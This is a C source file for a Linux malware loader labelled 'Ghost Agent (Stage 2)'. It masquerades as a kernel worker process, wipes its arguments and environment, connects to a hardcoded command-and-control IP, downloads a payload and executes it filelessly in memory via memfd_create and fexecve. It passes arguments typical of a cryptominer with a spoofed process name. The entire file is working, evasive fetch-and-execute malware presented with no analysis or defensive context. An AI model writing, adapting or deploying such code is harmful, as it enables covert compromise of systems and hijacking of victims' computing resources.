#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/prctl.h>
#include <signal.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <fcntl.h>
#include <errno.h>

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif

// Configuration
#define C2_IP "47.89.245.3"
#define C2_PAYLOAD_PORT 8081

int has_payload_run = 0;

void task_network() {
    usleep(100);
}

void task_crypto() {
    usleep(100);
}

void task_persistence() {
    usleep(100);
}

void task_evasion() {
    usleep(100);
}

void clean_environment(char **argv, char **envp) {
    // Masquerade process name
    prctl(PR_SET_NAME, "kworker/u16:0", 0, 0, 0);

    if (argv && argv[0]) {
        size_t len = strlen(argv[0]);
        memset(argv[0], 0, len);
        strncpy(argv[0], "kworker/u16:0-events_unbound", len);
    }

    if (envp) {
        for (char **env = envp; *env != 0; env++) {
            memset(*env, 0, strlen(*env));
        }
    }
}

// --- Payload Retrieval & Execution Logic ---

int connect_c2() {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) return -1;

    struct sockaddr_in server_addr;
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(C2_PAYLOAD_PORT);

    // In a real scenario, this would be the actual C2 IP
    if(inet_pton(AF_INET, C2_IP, &server_addr.sin_addr) <= 0) {
        close(sock);
        return -1;
    }

    if (connect(sock, (struct sockaddr *)&server_addr, sizeof(server_addr)) < 0) {
        close(sock);
        return -1;
    }
    return sock;
}

void deploy_payload() {
    if (has_payload_run) return;

    printf("[*] Agent: Connecting to C2 for Payload...\n");
    fflush(stdout);

    int sock = connect_c2();
    if (sock < 0) {
        printf("[-] Agent: Failed to connect to C2 Payload Server.\n");
        fflush(stdout);
        return;
    }

    // Read Size (4 bytes)
    unsigned int payload_size = 0;
    size_t bytes_read = 0;
    unsigned char size_buf[4];

    while(bytes_read < 4) {
        ssize_t r = recv(sock, size_buf + bytes_read, 4 - bytes_read, 0);
        if (r <= 0) break;
        bytes_read += (size_t)r;
    }

    if (bytes_read != 4) {
        printf("[-] Agent: Failed to read payload size.\n");
        fflush(stdout);
        close(sock);
        return;
    }

    memcpy(&payload_size, size_buf, 4);
    printf("[*] Agent: Receiving Payload (%u bytes)...\n", payload_size);
    fflush(stdout);

    // Read Payload
    unsigned char *payload = malloc(payload_size);
    if (!payload) {
        close(sock);
        return;
    }

    bytes_read = 0;
    while(bytes_read < payload_size) {
        ssize_t r = recv(sock, payload + bytes_read, payload_size - bytes_read, 0);
        if (r <= 0) break;
        bytes_read += (size_t)r;
    }

    if (bytes_read != (size_t)payload_size) {
        printf("[-] Agent: Incomplete payload download.\n");
        fflush(stdout);
        free(payload);
        close(sock);
        return;
    }

    printf("[+] Agent: Payload Downloaded. Executing filelessly...\n");
    fflush(stdout);
    close(sock);

    // Fileless Execution via memfd_create
    int fd = memfd_create("kworker_u16", MFD_CLOEXEC);
    if (fd < 0) {
        perror("[-] memfd_create failed");
        free(payload);
        return;
    }

    if (write(fd, payload, payload_size) != payload_size) {
        perror("[-] Write to memfd failed");
        close(fd);
        free(payload);
        return;
    }

    free(payload); // We don't need the buffer anymore, it's in kernel memory now

    // Reopen the file descriptor as read-only via /proc/self/fd/ to avoid ETXTBSY on fexecve
    char fd_path[64];
    snprintf(fd_path, sizeof(fd_path), "/proc/self/fd/%d", fd);

    int ro_fd = open(fd_path, O_RDONLY | O_CLOEXEC);
    if (ro_fd < 0) {
        perror("[-] Failed to reopen memfd as read-only");
        close(fd);
        return;
    }

    // We can close the original writeable fd now
    close(fd);

    // Fork and Execute
    pid_t pid = fork();
    if (pid == 0) {
        // Child Process

        // Construct fake argv
        char *new_argv[] = {
            "kworker/u16:0-events_unbound", // Spoofed name
            "--donate-level=0",
            "--cpu-max=50",
            NULL
        };

        // Construct clean envp
        char *new_envp[] = { NULL };

        // fexecve using the read-only file descriptor
        fexecve(ro_fd, new_argv, new_envp);

        // If we get here, it failed
        perror("[-] fexecve failed");
        exit(1);
    } else if (pid > 0) {
        // Parent Process
        printf("[+] Agent: Payload executed in child PID: %d\n", pid);
        fflush(stdout);
        close(ro_fd); // Parent doesn't need the FD anymore
        has_payload_run = 1;
    } else {
        perror("[-] Fork failed");
        close(ro_fd);
    }
}

int main(int argc, char **argv, char **envp) {
    clean_environment(argv, envp);

    printf("[*] Ghost Agent (Stage 2) Active. PID: %d\n", getpid());
    fflush(stdout);

    // Try to deploy payload immediately
    deploy_payload();

    while (1) {
        task_network();
        task_crypto();
        task_evasion();
        task_persistence();

        // Retry logic could go here if has_payload_run is 0
        if (!has_payload_run) {
             deploy_payload();
        }

        sleep(5);
    }
    return 0;
}
